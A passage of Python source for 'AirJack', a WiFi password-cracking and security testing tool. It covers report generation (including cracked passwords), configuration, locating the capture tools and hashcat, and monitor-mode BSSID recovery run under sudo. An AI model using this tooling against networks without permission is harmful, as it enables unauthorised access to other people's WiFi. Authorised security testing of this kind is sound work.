        self.log.info(f"Report generated and saved to: {export_path}")
        return export_path

    def _flatten_report_data(self) -> Dict[str, Any]:
        """Flatten nested report data for CSV export.

        Returns:
            Dict[str, Any]: Flattened data
        """
        flat_data = {
            'timestamp': self.report_data['timestamp'],
            'dry_run': self.report_data.get('dry_run', False),
            'airjack_version': self.report_data['airjack_version'],
            'networks_scanned': self.report_data['networks_scanned']
        }

        # Add target network info
        if self.report_data['target_network']:
            for k, v in self.report_data['target_network'].items():
                flat_data[f'target_{k}'] = v

        # Add capture info
        if self.report_data['capture_info']:
            for k, v in self.report_data['capture_info'].items():
                flat_data[f'capture_{k}'] = v

        # Add cracking info
        if self.report_data['cracking_info']:
            for k, v in self.report_data['cracking_info'].items():
                flat_data[f'cracking_{k}'] = v

        # Add summary
        if 'summary' in self.report_data:
            flat_data['summary'] = self.report_data['summary']

        return flat_data

    def _generate_summary(self) -> str:
        """Generate a summary of the security test.

        Returns:
            str: Summary text
        """
        summary = []

        # Networks overview
        summary.append(f"Scanned {self.report_data['networks_scanned']} networks.")

        if 'network_security_assessment' in self.report_data:
            assessment = self.report_data['network_security_assessment']
            summary.append(f"Found {assessment.get('wpa3_networks', 0)} WPA3 networks, "
                        f"{assessment.get('wpa2_networks', 0)} WPA2 networks, and "
                        f"{assessment.get('weak_networks', 0)} networks with weak security.")

        # Target network
        if self.report_data['target_network']:
            target = self.report_data['target_network']
            summary.append(f"Targeted network '{target['ssid']}' using {target['security']} security.")

        # Cracking result
        if self.report_data['cracking_info']:
            cracking = self.report_data['cracking_info']
            if cracking.get('password_found', False):
                summary.append(f"Successfully cracked password using {cracking['method']} attack.")

                if 'password_strength' in cracking:
                    strength = cracking['password_strength']
                    summary.append(f"Password strength score: {strength['score']}/5.")
            else:
                summary.append(f"Unable to crack password using {cracking['method']} attack.")

        # Join summary points
        return " ".join(summary)

    def _generate_text_report(self) -> str:
        """Generate a text format report.

        Returns:
            str: Text report
        """
        report = []

        # Title and timestamp
        report.append("==================================")
        report.append("         AirJack Security Report         ")
        report.append("==================================")
        report.append("")

        if self.report_data.get('dry_run'):
            report.append("*** DRY RUN — simulated only. No handshake was captured and no")
            report.append("    cracking was performed; capture/cracking figures are placeholders. ***")
            report.append("")

        report.append(f"Date: {datetime.fromisoformat(self.report_data['timestamp']).strftime('%Y-%m-%d %H:%M:%S')}")
        report.append(f"AirJack Version: {self.report_data['airjack_version']}")
        report.append("")

        # Summary
        report.append("=== Summary ===")
        report.append(self.report_data['summary'])
        report.append("")

        # Network scan results
        report.append("=== Network Scan Results ===")
        report.append(f"Total Networks Scanned: {self.report_data['networks_scanned']}")

        if 'network_security_assessment' in self.report_data:
            assessment = self.report_data['network_security_assessment']
            report.append(f"WPA3 Networks: {assessment.get('wpa3_networks', 0)}")
            report.append(f"WPA2 Networks: {assessment.get('wpa2_networks', 0)}")
            report.append(f"Weak Security Networks: {assessment.get('weak_networks', 0)}")
        report.append("")

        # Target network
        if self.report_data['target_network']:
            target = self.report_data['target_network']
            report.append("=== Target Network ===")
            report.append(f"SSID: {target['ssid']}")
            report.append(f"BSSID: {target['bssid']}")
            report.append(f"Security: {target['security']}")
            report.append(f"Channel: {target['channel']}")
            report.append(f"WPA3: {'Yes' if target.get('is_wpa3', False) else 'No'}")
            report.append("")

        # Handshake capture
        if self.report_data['capture_info']:
            capture = self.report_data['capture_info']
            report.append("=== Handshake Capture ===")
            report.append(f"Capture Time: {datetime.fromisoformat(capture['capture_time']).strftime('%Y-%m-%d %H:%M:%S')}")
            report.append(f"Duration: {capture['duration']:.2f} seconds")
            report.append(f"Capture File: {capture['capture_file']}")
            report.append(f"Hashcat File: {capture['hashcat_file']}")
            report.append("")

        # Cracking results
        if self.report_data['cracking_info']:
            cracking = self.report_data['cracking_info']
            report.append("=== Password Cracking ===")
            report.append(f"Method: {cracking['method']}")
            report.append(f"Password Found: {'Yes' if cracking.get('password_found', False) else 'No'}")

            if cracking.get('password_found', False):
                report.append(f"Password: {cracking['password']}")
                report.append(f"Time to Crack: {cracking.get('duration', 'N/A'):.2f} seconds")

                if 'password_strength' in cracking:
                    strength = cracking['password_strength']
                    report.append("")
                    report.append("=== Password Strength Assessment ===")
                    report.append(f"Strength Score: {strength['score']}/5")
                    report.append(f"Length: {strength['length']} characters")
                    report.append(f"Character Types: {strength['char_types']}/4")
                    report.append(f"Has Uppercase: {'Yes' if strength['has_uppercase'] else 'No'}")
                    report.append(f"Has Lowercase: {'Yes' if strength['has_lowercase'] else 'No'}")
                    report.append(f"Has Digits: {'Yes' if strength['has_digits'] else 'No'}")
                    report.append(f"Has Special Characters: {'Yes' if strength['has_special'] else 'No'}")

            report.append("")

        # Recommendations
        if self.report_data['recommendations']:
            report.append("=== Security Recommendations ===")
            for i, rec in enumerate(self.report_data['recommendations'], 1):
                report.append(f"{i}. [{rec['severity']}] {rec['description']}")
            report.append("")

        # Footer
        report.append("==================================")
        report.append("This report is for educational purposes only.")
        report.append("Only test networks you own or have permission to test.")
        report.append("==================================")

        return "\n".join(report)

    def _generate_html_report(self) -> str:
        """Generate an HTML format report.

        Returns:
            str: HTML report
        """
        # Basic HTML report template
        html = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AirJack Security Report</title>
    <style>
        body {{ font-family: Arial, sans-serif; line-height: 1.6; margin: 0; padding: 20px; color: #333; }}
        h1, h2, h3 {{ color: #2c3e50; }}
        h1 {{ border-bottom: 2px solid #3498db; padding-bottom: 10px; }}
        h2 {{ border-bottom: 1px solid #bdc3c7; padding-bottom: 5px; margin-top: 30px; }}
        .container {{ max-width: 800px; margin: 0 auto; }}
        .summary {{ background-color: #f8f9fa; padding: 15px; border-left: 4px solid #3498db; margin: 20px 0; }}
        table {{ border-collapse: collapse; width: 100%; margin: 20px 0; }}
        th, td {{ text-align: left; padding: 12px 15px; border-bottom: 1px solid #ddd; }}
        th {{ background-color: #f2f2f2; }}
        tr:hover {{ background-color: #f5f5f5; }}
        .recommendation {{ margin: 10px 0; padding: 10px; border-left: 4px solid #ddd; }}
        .high {{ border-color: #e74c3c; }}
        .medium {{ border-color: #f39c12; }}
        .low {{ border-color: #3498db; }}
        .footer {{ margin-top: 50px; text-align: center; font-size: 0.8em; color: #7f8c8d; }}
    </style>
</head>
<body>
    <div class="container">
        <h1>AirJack Security Report</h1>
        {'<div class="recommendation high"><strong>DRY RUN</strong> — simulated only. No handshake was captured and no cracking was performed; capture/cracking figures below are placeholders.</div>' if self.report_data.get('dry_run') else ''}

        <p><strong>Date:</strong> {datetime.fromisoformat(self.report_data['timestamp']).strftime('%Y-%m-%d %H:%M:%S')}</p>
        <p><strong>AirJack Version:</strong> {self.report_data['airjack_version']}</p>

        <div class="summary">
            <h3>Summary</h3>
            <p>{self.report_data['summary']}</p>
        </div>

        <h2>Network Scan Results</h2>
        <p><strong>Total Networks Scanned:</strong> {self.report_data['networks_scanned']}</p>
        """

        # Add network security assessment
        if 'network_security_assessment' in self.report_data:
            assessment = self.report_data['network_security_assessment']
            html += f"""
        <table>
            <tr>
                <th>Security Type</th>
                <th>Count</th>
            </tr>
            <tr>
                <td>WPA3 Networks</td>
                <td>{assessment.get('wpa3_networks', 0)}</td>
            </tr>
            <tr>
                <td>WPA2 Networks</td>
                <td>{assessment.get('wpa2_networks', 0)}</td>
            </tr>
            <tr>
                <td>Weak Security Networks</td>
                <td>{assessment.get('weak_networks', 0)}</td>
            </tr>
        </table>
            """

        # Add target network
        if self.report_data['target_network']:
            target = self.report_data['target_network']
            html += f"""
        <h2>Target Network</h2>
        <table>
            <tr>
                <th>Property</th>
                <th>Value</th>
            </tr>
            <tr>
                <td>SSID</td>
                <td>{target['ssid']}</td>
            </tr>
            <tr>
                <td>BSSID</td>
                <td>{target['bssid']}</td>
            </tr>
            <tr>
                <td>Security</td>
                <td>{target['security']}</td>
            </tr>
            <tr>
                <td>Channel</td>
                <td>{target['channel']}</td>
            </tr>
            <tr>
                <td>WPA3</td>
                <td>{'Yes' if target.get('is_wpa3', False) else 'No'}</td>
            </tr>
        </table>
            """

        # Add handshake capture
        if self.report_data['capture_info']:
            capture = self.report_data['capture_info']
            html += f"""
        <h2>Handshake Capture{' (simulated — dry run)' if self.report_data.get('dry_run') else ''}</h2>
        <table>
            <tr>
                <th>Property</th>
                <th>Value</th>
            </tr>
            <tr>
                <td>Capture Time</td>
                <td>{datetime.fromisoformat(capture['capture_time']).strftime('%Y-%m-%d %H:%M:%S')}</td>
            </tr>
            <tr>
                <td>Duration</td>
                <td>{capture['duration']:.2f} seconds</td>
            </tr>
            <tr>
                <td>Capture File</td>
                <td>{capture['capture_file']}</td>
            </tr>
            <tr>
                <td>Hashcat File</td>
                <td>{capture['hashcat_file']}</td>
            </tr>
        </table>
            """

        # Add cracking results
        if self.report_data['cracking_info']:
            cracking = self.report_data['cracking_info']
            html += f"""
        <h2>Password Cracking{' (simulated — dry run)' if self.report_data.get('dry_run') else ''}</h2>
        <table>
            <tr>
                <th>Property</th>
                <th>Value</th>
            </tr>
            <tr>
                <td>Method</td>
                <td>{cracking['method']}</td>
            </tr>
            <tr>
                <td>Password Found</td>
                <td>{'Yes' if cracking.get('password_found', False) else 'No'}</td>
            </tr>
            """

            if cracking.get('password_found', False):
                html += f"""
            <tr>
                <td>Password</td>
                <td>{cracking['password']}</td>
            </tr>
            <tr>
                <td>Time to Crack</td>
                <td>{cracking.get('duration', 'N/A'):.2f} seconds</td>
            </tr>
        </table>
                """

                # Add password strength if available
                if 'password_strength' in cracking:
                    strength = cracking['password_strength']
                    html += f"""
        <h2>Password Strength Assessment</h2>
        <table>
            <tr>
                <th>Property</th>
                <th>Value</th>
            </tr>
            <tr>
                <td>Strength Score</td>
                <td>{strength['score']}/5</td>
            </tr>
            <tr>
                <td>Length</td>
                <td>{strength['length']} characters</td>
            </tr>
            <tr>
                <td>Character Types</td>
                <td>{strength['char_types']}/4</td>
            </tr>
            <tr>
                <td>Has Uppercase</td>
                <td>{'Yes' if strength['has_uppercase'] else 'No'}</td>
            </tr>
            <tr>
                <td>Has Lowercase</td>
                <td>{'Yes' if strength['has_lowercase'] else 'No'}</td>
            </tr>
            <tr>
                <td>Has Digits</td>
                <td>{'Yes' if strength['has_digits'] else 'No'}</td>
            </tr>
            <tr>
                <td>Has Special Characters</td>
                <td>{'Yes' if strength['has_special'] else 'No'}</td>
            </tr>
        </table>
                    """
            else:
                html += "</table>"

        # Add recommendations
        if self.report_data['recommendations']:
            html += """
        <h2>Security Recommendations</h2>
            """

            for rec in self.report_data['recommendations']:
                severity_class = rec['severity'].lower()
                html += f"""
        <div class="recommendation {severity_class}">
            <strong>[{rec['severity']}]</strong> {rec['description']}
        </div>
                """

        # Footer
        html += """
        <div class="footer">
            <p>This report is for educational purposes only.</p>
            <p>Only test networks you own or have permission to test.</p>
        </div>
    </div>
</body>
</html>
        """

        return html


class WiFiCracker:
    """Main class for WiFi security testing functionality."""
    
    def __init__(self, args: argparse.Namespace):
        """Initialize the WiFi cracker with command-line arguments.
        
        Args:
            args: Command-line arguments parsed by argparse
        """
        self.args = args

        # Platform flag, needed early (setup_tools consults it to pick the
        # default capture backend). The heavy backend objects are created
        # further down, once logging is up.
        self.is_macos = (sys.platform == "darwin")

        # Load config if specified or available
        self.config_manager = ConfigManager()
        self.config = self.config_manager.load_config(args.config)
        
        # Apply config to args (command line takes precedence)
        self._apply_config_to_args()
        
        self.setup_logging()
        self.setup_tools()
        self.networks = []
        self._vendor_db = None  # Lazily loaded OUI->vendor map (oui-vendors.json)
        self.scan_found_nothing = False  # True only on a genuinely empty scan
        self.saved_ssid = None  # Track disconnected network for reconnection
        self.cracked_password = None  # Set by _run_hashcat on a successful crack
        self.crack_method = None      # Human-readable attack method for the report
        self.default_interface = detect_wifi_interface_mac()
        self.resolved_interface = None

        # Platform Wi-Fi backend. macOS uses CoreWLAN directly (as before);
        # other platforms (Linux) route scan / interface / capture control
        # through a per-OS backend that yields the same network-dict shape.
        # self.is_macos was set at the top of __init__.
        self.linux_wifi = None
        if self.is_macos:
            # Initialize CoreWLAN
            self.cwlan_client = CoreWLAN.CWWiFiClient.sharedWiFiClient()
            self.cwlan_interface = self.cwlan_client.interface()
        else:
            from wifi_linux import LinuxWiFi
            self.cwlan_client = None
            self.cwlan_interface = None
            self.linux_wifi = LinuxWiFi(log=self.log)
        
        # Output files (from config or defaults)
        self.capture_file = self.args.capture_file
        self.hashcat_file = self.args.hashcat_file

        # Optional rich console for a nicer UI; None → plain output everywhere.
        self.console = Console() if _RICH_AVAILABLE else None

        # Fancy banner
        if not self.args.no_banner:
            f = Figlet(font='big')
            banner = f.renderText('AirJack')
            if self.console is not None:
                self.console.print(f"[bold cyan]{banner}[/]", highlight=False)
                self.console.print(Panel(
                    "WiFi Security Testing Tool — For Educational Purposes Only\n"
                    "[bold yellow]WARNING:[/] Only use on networks you own or have permission to test!",
                    border_style="cyan", expand=False))
            else:
                print('\n' + banner)
                print("WiFi Security Testing Tool - For Educational Purposes Only")
                print("WARNING: Only use on networks you own or have permission to test!\n")
            
    def _apply_config_to_args(self):
        """Apply configuration values to args if not specified on command line."""
        # Helper to convert string to boolean
        def str_to_bool(s: str) -> bool:
            return s.lower() in ('true', 'yes', '1', 'on')

        # Set defaults for required arguments (always needed, even without config)
        if self.args.capture_file is None:
            self.args.capture_file = self.config.get('capture_file', "capture.pcap") if self.config else "capture.pcap"

        if self.args.hashcat_file is None:
            self.args.hashcat_file = self.config.get('hashcat_file', "capture.hc22000") if self.config else "capture.hc22000"

        if self.args.auth_timeout is None:
            if self.config and 'auth_timeout' in self.config:
                self.args.auth_timeout = int(self.config['auth_timeout'])
            else:
                self.args.auth_timeout = 60  # Default timeout

        # Capture wait time. Precedence: --wait > config capture_timeout > ask.
        # A value supplied on the command line is validated now so a typo fails
        # fast instead of silently falling back later. If nothing is given we
        # leave self.capture_timeout None and prompt just before capturing.
        self.capture_timeout = None
        if self.args.wait is not None:
            seconds = parse_duration(self.args.wait)
            if seconds is None:
                raise ValueError(
                    f"Invalid --wait value '{self.args.wait}'. "
                    "Use a duration like 10m, 3h, 1d or 2w.")
            self.capture_timeout = seconds
        elif self.config and self.config.get('capture_timeout'):
            # Config may carry an old numeric (seconds) value or a new "10m"
            # style string; parse_duration with a seconds default handles both.
            self.capture_timeout = parse_duration(
                self.config['capture_timeout'], default_unit="s")

        # Only apply config if available
        if self.config:
                
            if self.args.hashcat_path is None:
                self.args.hashcat_path = self.config.get('hashcat_path', None)

            if self.args.airsnare_path is None:
                self.args.airsnare_path = self.config.get('airsnare_path', None)

            if self.args.zizzania_path is None:
                self.args.zizzania_path = self.config.get('zizzania_path', None)

            if self.args.capture_tool is None:
                self.args.capture_tool = self.config.get('capture_tool', None)

            if self.args.interface is None:
                self.args.interface = self.config.get('interface', None)

            # Boolean flags (only set to True if in config and not set via command line)
            if not self.args.cleanup and 'cleanup' in self.config:
                self.args.cleanup = str_to_bool(self.config['cleanup'])
                
            if not self.args.deauth and 'deauth' in self.config:
                self.args.deauth = str_to_bool(self.config['deauth'])
                
            if not self.args.optimize and 'optimize' in self.config:
                self.args.optimize = str_to_bool(self.config['optimize'])
                
            if not self.args.verbose and 'verbose' in self.config:
                self.args.verbose = str_to_bool(self.config['verbose'])
    
    def setup_logging(self):
        """Configure a named logger for AirJack.

        Uses a dedicated 'airjack' logger (not the root logger) to avoid
        polluting other modules' log output when AirJack is imported as a
        library. Adds a StreamHandler only once to prevent duplicate lines
        if WiFiCracker is instantiated more than once in the same process.
        """
        log_level = logging.DEBUG if self.args.verbose else logging.INFO
        logger = logging.getLogger('airjack')
        logger.setLevel(log_level)
        if not logger.handlers:
            handler = logging.StreamHandler()
            handler.setFormatter(logging.Formatter(
                '%(asctime)s [%(levelname)s] %(message)s',
                datefmt='%Y-%m-%d %H:%M:%S'
            ))
            logger.addHandler(handler)
        self.log = logger
    
    def setup_tools(self):
        """Set up paths to external tools and verify their existence."""
        # Priority order:
        # 1. Command-line arguments (--hashcat-path, --airsnare-path)
        # 2. Config file values
        # 3. Smart detection (Homebrew-first, then manual builds)
        # 4. Hardcoded fallback defaults

        # Capture backend selection: prefer explicit choice, otherwise auto preferring airsnare
        preferred_capture = (self.args.capture_tool.lower()
                             if getattr(self.args, 'capture_tool', None)
                             else None)

        # Paths
        z_path = self.args.zizzania_path or find_tool_path('zizzania', manual_locations=[
            join(BASE_DIR, 'zizzania', 'src', 'zizzania')
        ]) or join(expanduser('~'), 'zizzania', 'src', 'zizzania')
        a_path = self.args.airsnare_path or find_tool_path('airsnare', manual_locations=[
            join(BASE_DIR, 'airsnare', 'src', 'airsnare')
        ]) or join(expanduser('~'), 'airsnare', 'src', 'airsnare')

        # Decide capture tool.
        #   macOS: prefer airsnare (actively maintained), else zizzania.
        #   Linux: default to the built-in scapy backend — zizzania/airsnare
        #          remain fully supported but optional (external builds).
        if preferred_capture:
            self.capture_tool = preferred_capture
        elif self.is_macos:
            self.capture_tool = 'airsnare' if is_executable(a_path) else 'zizzania'
        else:
            self.capture_tool = 'scapy'

        # Assign capture path. The scapy backend has no external binary.
        if self.capture_tool == 'scapy':
            self.capture_path = None
        elif self.capture_tool == 'zizzania':
            self.capture_path = z_path
        else:
            self.capture_path = a_path

        # The scapy backend needs the scapy module rather than an executable.
        if self.capture_tool == 'scapy':
            try:
                import scapy  # noqa: F401
            except ImportError:
                self.log.error("The 'scapy' capture backend requires the scapy "
                               "package: pip install scapy")
                if not self.args.ignore_missing:
                    sys.exit(1)

        # Enforce requested backend presence
        if preferred_capture == 'zizzania' and not is_executable(self.capture_path):
            self.log.error(f"Requested capture tool 'zizzania' not found at {self.capture_path}")
            if not self.args.ignore_missing:
                sys.exit(1)
        if preferred_capture == 'airsnare' and not is_executable(self.capture_path):
            self.log.error(f"Requested capture tool 'airsnare' not found at {self.capture_path}")
            if not self.args.ignore_missing:
                sys.exit(1)

        if self.args.hashcat_path:
            self.hashcat_path = self.args.hashcat_path
        else:
            detected = find_tool_path('hashcat')
            self.hashcat_path = detected or join(expanduser('~'), 'hashcat', 'hashcat')

        # hcxpcapngtool converts pcap → hashcat-22000; detect early so the error
        # is shown at startup rather than after a 10-minute capture session.
        self.hcxpcapngtool_path = shutil.which('hcxpcapngtool') or 'hcxpcapngtool'

        # Validate tool paths if not in dry_run mode
        if not self.args.dry_run:
            missing_tools = []

            if not exists(self.hashcat_path):
                missing_tools.append(f"hashcat: {self.hashcat_path}")
                homebrew_hashcat = find_tool_path('hashcat')
                if homebrew_hashcat:
                    self.log.info(f"Hint: Found hashcat at {homebrew_hashcat}")
                    self.log.info(f"Use --hashcat-path {homebrew_hashcat} or add to config file")

            if self.capture_tool != 'scapy' and not is_executable(self.capture_path):
                missing_tools.append(f"{self.capture_tool}: {self.capture_path}")
                found_airsnare = find_tool_path('airsnare')
                found_zizzania = find_tool_path('zizzania')
                if found_zizzania:
                    self.log.info(f"Hint: Found zizzania at {found_zizzania}")
                    self.log.info(f"Use --zizzania-path {found_zizzania} or add to config file")
                if found_airsnare:
                    self.log.info(f"Hint: Found airsnare at {found_airsnare}")
                    self.log.info(f"Use --airsnare-path {found_airsnare} or add to config file")

            # Check hcxpcapngtool separately — it is only needed after capture,
            # but missing it wastes the entire capture session.
            if not shutil.which('hcxpcapngtool'):
                missing_tools.append("hcxpcapngtool (from hcxtools): not found in PATH")

            if missing_tools:
                self.log.error("Missing required tools:")
                for tool in missing_tools:
                    self.log.error(f"  - {tool}")
                self.log.error("")
                self.log.error("Solutions:")
                self.log.error("  brew tap rtulke/airsnare && brew install airsnare hashcat hcxtools")
                if not self.args.ignore_missing:
                    sys.exit(1)

        self.log.debug(f"Using hashcat: {self.hashcat_path}")
        self.log.debug(f"Using hcxpcapngtool: {self.hcxpcapngtool_path}")
        self.log.debug(f"Using capture backend ({self.capture_tool}): {self.capture_path}")

    def _bind_cwlan_interface(self, name: Optional[str]) -> None:
        """Point the CoreWLAN scan/association object at a specific device.

        __init__ binds the system default interface; this re-binds to the
        interface the user selected (``-i`` or interactive choice) so scanning
        and association actually use that card on a multi-adapter machine. If
        CoreWLAN does not know the name — e.g. a USB dongle with no native macOS
        driver — the default binding is kept and the caller is warned, because
        CoreWLAN cannot scan an interface it does not expose.
        """
        if not name:
            return
        try:
            if self.cwlan_interface is not None \
                    and self.cwlan_interface.interfaceName() == name:
                return  # already bound to this device
            iface = self.cwlan_client.interfaceWithName_(name)
        except Exception:
            iface = None
        if iface is not None:
            self.cwlan_interface = iface
        else:
            self.log.warning(
                f"CoreWLAN does not expose interface '{name}' — it cannot be "
                "used for scanning (USB Wi-Fi adapters often lack a native "
                "macOS driver). Falling back to the default interface.")

    def resolve_interface(self) -> Optional[str]:
        """Determine which Wi-Fi interface to use (with interactive fallback)."""
        if self.resolved_interface:
            return self.resolved_interface

        # Linux: resolve via sysfs (honours -i when it names a wireless device).
        if not self.is_macos:
            self.resolved_interface = self.linux_wifi.resolve_interface(self.args.interface)
            return self.resolved_interface

        # CLI override
        if self.args.interface:
            self.resolved_interface = self.args.interface
            return self.resolved_interface

        # Auto-detected default
        if self.default_interface:
            self.resolved_interface = self.default_interface
            return self.resolved_interface

        # CoreWLAN current interface
        try:
            cw_iface = self.cwlan_interface.interfaceName()
            if cw_iface:
                self.resolved_interface = cw_iface
                return self.resolved_interface
        except Exception:
            pass

        # Interactive selection from detected interfaces
        candidates = list_wifi_interfaces_mac()
        if len(candidates) == 1:
            self.resolved_interface = candidates[0]
            return self.resolved_interface
        elif len(candidates) > 1:
            print("\nDetected Wi-Fi interfaces:")
            for idx, name in enumerate(candidates, start=1):
                print(f"  {idx}) {name}")
            try:
                choice = input(f"Select interface [1-{len(candidates)}] (default 1): ").strip()
                if choice == "":
                    self.resolved_interface = candidates[0]
                else:
                    sel = int(choice)
                    if sel < 1 or sel > len(candidates):
                        self.log.error("Invalid selection, falling back to first interface.")
                        self.resolved_interface = candidates[0]
                    else:
                        self.resolved_interface = candidates[sel - 1]
                return self.resolved_interface
            except (ValueError, EOFError, KeyboardInterrupt):
                self.log.error("Interface selection cancelled or invalid, using first candidate.")
                self.resolved_interface = candidates[0]
                return self.resolved_interface

        # Last resort
        self.resolved_interface = "en0"
        return self.resolved_interface

    @staticmethod
    def _is_macos_15_plus() -> bool:
        """True on macOS 15 (Sequoia) or later, where CoreWLAN redacts BSSIDs."""
        try:
            return int(platform.mac_ver()[0].split('.')[0]) >= 15
        except Exception:
            return False

    def _note_bssid_source(self) -> None:
        """Tell the user, once, where BSSIDs will actually come from."""
        if self._is_macos_15_plus():
            self.log.info("macOS 15+/26: BSSIDs are recovered via monitor mode during "
                          "the scan (this needs sudo and briefly drops Wi-Fi).")

    def _recover_bssids_via_monitor(self, channels) -> list:
        """Recover CoreWLAN-redacted BSSIDs (macOS 15+/26) via monitor mode.

        Tries an in-process RFMON scan first — on machines where /dev/bpf is
        accessible without root (e.g. Wireshark's ChmodBPF) this avoids a sudo
        prompt entirely — and falls back to re-invoking this file under sudo.
        Returns a list of {bssid, ssid, channel} dicts.
        """
        try:
            iface_name = self.cwlan_interface.interfaceName()
        except Exception:
            iface_name = self.resolve_interface() or "en0"
        chan_list = sorted(set(channels)) if channels else None

        # Remember the current network so run()'s finally-block can reconnect.
        # CoreWLAN's ssid() can momentarily return None right before/after a
        # disassociate, so fall back to networksetup — otherwise saved_ssid stays
        # empty and the finally-block silently skips the reconnect, leaving the
        # user offline until they recover the interface by hand.
        if not self.saved_ssid:
            try:
                cur = self.cwlan_interface.ssid()
            except Exception:
                cur = None
            if not cur:
                try:
                    out = subprocess.run(
                        ["networksetup", "-getairportnetwork", iface_name],
                        capture_output=True, text=True, timeout=5).stdout
                    marker = "Current Wi-Fi Network:"
                    if marker in out:
                        name = out.split(marker, 1)[1].strip()
                        if name and "not associated" not in name.lower():
                            cur = name
                except Exception:
                    cur = None
            if cur:
                self.saved_ssid = cur

        # 1) In-process attempt — only worth trying (it disassociates Wi-Fi and
        # spins up tcpdump) when RFMON can actually succeed unprivileged: we are
        # already root, or /dev/bpf* is readable (e.g. Wireshark's ChmodBPF).
        # Otherwise skip straight to sudo to avoid a doomed Wi-Fi drop.
        can_inprocess = (hasattr(os, "geteuid") and os.geteuid() == 0) or \
            any(os.access(f"/dev/bpf{i}", os.R_OK) for i in range(8))
        if can_inprocess:
            self.log.info("Recovering BSSIDs via monitor mode (this briefly drops Wi-Fi)...")
            try:
                results = monitor_bssid_scan(interface=iface_name, channels=chan_list)
            except Exception as e:
                self.log.debug(f"In-process monitor scan failed: {e}")
                results = []
            if results:
                return results

        # 2) Privileged fallback: re-invoke airjack under sudo.
        self.log.warning("Monitor mode needs elevated privileges here; requesting sudo "
                         "(this is the same elevation the capture step uses)...")
        try:
            if subprocess.run(["sudo", "-v"]).returncode != 0:
                self.log.error("sudo authentication failed; cannot recover BSSIDs.")
                return []
        except Exception as e:
            self.log.error(f"Could not run sudo: {e}")
            return []

        # The child runs as root but must import scapy/CoreWLAN, which are often
        # installed only for the invoking user (pip --user or a venv) and are
        # NOT on root's default import path. Pass the interpreter's own
        # site-packages via PYTHONPATH and tell sudo to preserve it, otherwise
        # the child fails at `import CoreWLAN`/`import scapy`.
        import site
        py_paths = [p for p in sys.path if p and 'site-packages' in p]
        try:
            py_paths.append(site.getusersitepackages())
        except Exception:
            pass
        env = dict(os.environ)
        env['PYTHONPATH'] = os.pathsep.join(
            dict.fromkeys(filter(None, py_paths + [env.get('PYTHONPATH', '')])))

        script = os.path.abspath(__file__)
        cmd = ["sudo", "--preserve-env=PYTHONPATH", "-n", sys.executable, script,
               "--mon-bssid-scan", "-i", iface_name]
        if chan_list:
            cmd += ["--mon-channels", ",".join(str(c) for c in chan_list)]
        try:
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=150, env=env)
        except subprocess.TimeoutExpired:
            self.log.error("Monitor-mode scan timed out.")
            return []
        out = (proc.stdout or "").strip()
        if not out:
            self.log.error("Monitor-mode scan produced no output. "
                           f"{(proc.stderr or '').strip()[:200]}")
            return []
        try:
            data = json.loads(out.splitlines()[-1])
        except Exception as e:
            self.log.error(f"Could not parse monitor-scan output: {e}")
            self.log.debug(f"stdout={out!r} stderr={(proc.stderr or '')!r}")
            return []
        if not data.get("ok"):
            self.log.error(f"Monitor-mode scan error: {data.get('error')}")
        return data.get("bssids", []) or []

    def _merge_recovered_bssids(self, recovered) -> None:
        """Fill missing BSSIDs on self.networks from monitor-mode results,
        matching by SSID (channel as tie-breaker) and falling back to a
        channel-only match for hidden SSIDs."""
        missing_before = sum(1 for n in self.networks if not n['bssid'])
        by_ssid = {}
        for r in recovered:
            ssid = r.get('ssid')
            if ssid:
                by_ssid.setdefault(ssid, []).append(r)
        # Seed with BSSIDs CoreWLAN already provided (lowercased, as recovered
        # entries are), so a recovered duplicate is never assigned to a second,
        # different network on a mixed/rescan pass.
        used = {n['bssid'].lower() for n in self.networks if n['bssid']}
        matched = 0
        for net in self.networks:
            if net['bssid']:
                continue
            cands = by_ssid.get(net['ssid'], [])
            pick = None
            for r in cands:                      # same SSID + same channel
                if r['bssid'] not in used and r.get('channel') == net['channel_number']:
                    pick = r
                    break
            if pick is None:                     # same SSID, any channel
                for r in cands:
                    if r['bssid'] not in used:
                        pick = r
                        break
            if pick is None and (not net['ssid'] or net['ssid'] == "<hidden>"):
                # Hidden SSID only: match by channel, but ONLY to a recovered AP
                # that is itself hidden (ssid-less). We must not grab a named
                # AP's BSSID here — that would aim the capture at the wrong AP.
                # If no hidden AP is on this channel, leave it unresolved.
                pick = next((r for r in recovered
                             if r['bssid'] not in used
                             and not r.get('ssid')
                             and r.get('channel') == net['channel_number']), None)
            if pick is not None:
                net['bssid'] = pick['bssid'].upper()
                used.add(pick['bssid'])
                matched += 1

        # Add APs seen only via monitor mode. In the denied/timeout path CoreWLAN
        # redacts SSIDs, so the SSID-based fill above cannot match named APs and
        # they would be dropped. Rather than guess a channel match onto a redacted
        # placeholder (which would risk targeting the wrong AP), we surface the
        # real beacon data directly: any recovered AP with a real SSID + BSSID
        # that was not used to fill an existing entry becomes its own entry.
        added = 0
        leftovers = [r for r in recovered if r.get('ssid') and r['bssid'] not in used]
        if leftovers:
            chan_objs = {}
            try:
                for cw in (self.cwlan_interface.supportedWLANChannels() or []):
                    chan_objs.setdefault(cw.channelNumber(), cw)
            except Exception:
                pass
            for r in leftovers:
                ch = r.get('channel')
                self.networks.append({
                    'ssid': r['ssid'],
                    'bssid': r['bssid'].upper(),
                    'rssi': r.get('rssi'),
                    'channel_object': chan_objs.get(ch),
                    'channel_number': ch if isinstance(ch, int) else '-',
                    'security': 'Unknown',
                    'is_wpa3': False,
                })
                used.add(r['bssid'])
                added += 1

        self.log.info(f"Recovered {matched}/{missing_before} redacted BSSID(s) via "
                      f"monitor mode; added {added} seen only in monitor mode.")

    def request_location_permission(self) -> bool:
        """Request permission to use location services for WiFi scanning.

        Returns:
            bool: True if authorized, False otherwise
        """
        # Location Services is a macOS concept only. On Linux there is no such
        # gate (BSSIDs come straight from iw), so authorization is a no-op.
        if not self.is_macos:
            return True

        # macOS never shows the Location Services prompt to a root process, and
        # a sudo run is attributed to root rather than the terminal app — so no
        # entry is created. The main process must run unprivileged; AirJack
        # elevates only the capture backend later.
        if hasattr(os, "geteuid") and os.geteuid() == 0:
            self.log.warning("Running as root (sudo): macOS will not present the Location "
                             "Services prompt for a root process, so no entry is created.")
            self.log.warning("Run AirJack WITHOUT sudo — it requests elevation only for the "
                             "capture backend when it is actually needed.")

        # Initialize CoreLocation. A delegate must be set and the run loop must
        # be serviced (see the wait loop below) or the prompt never appears and
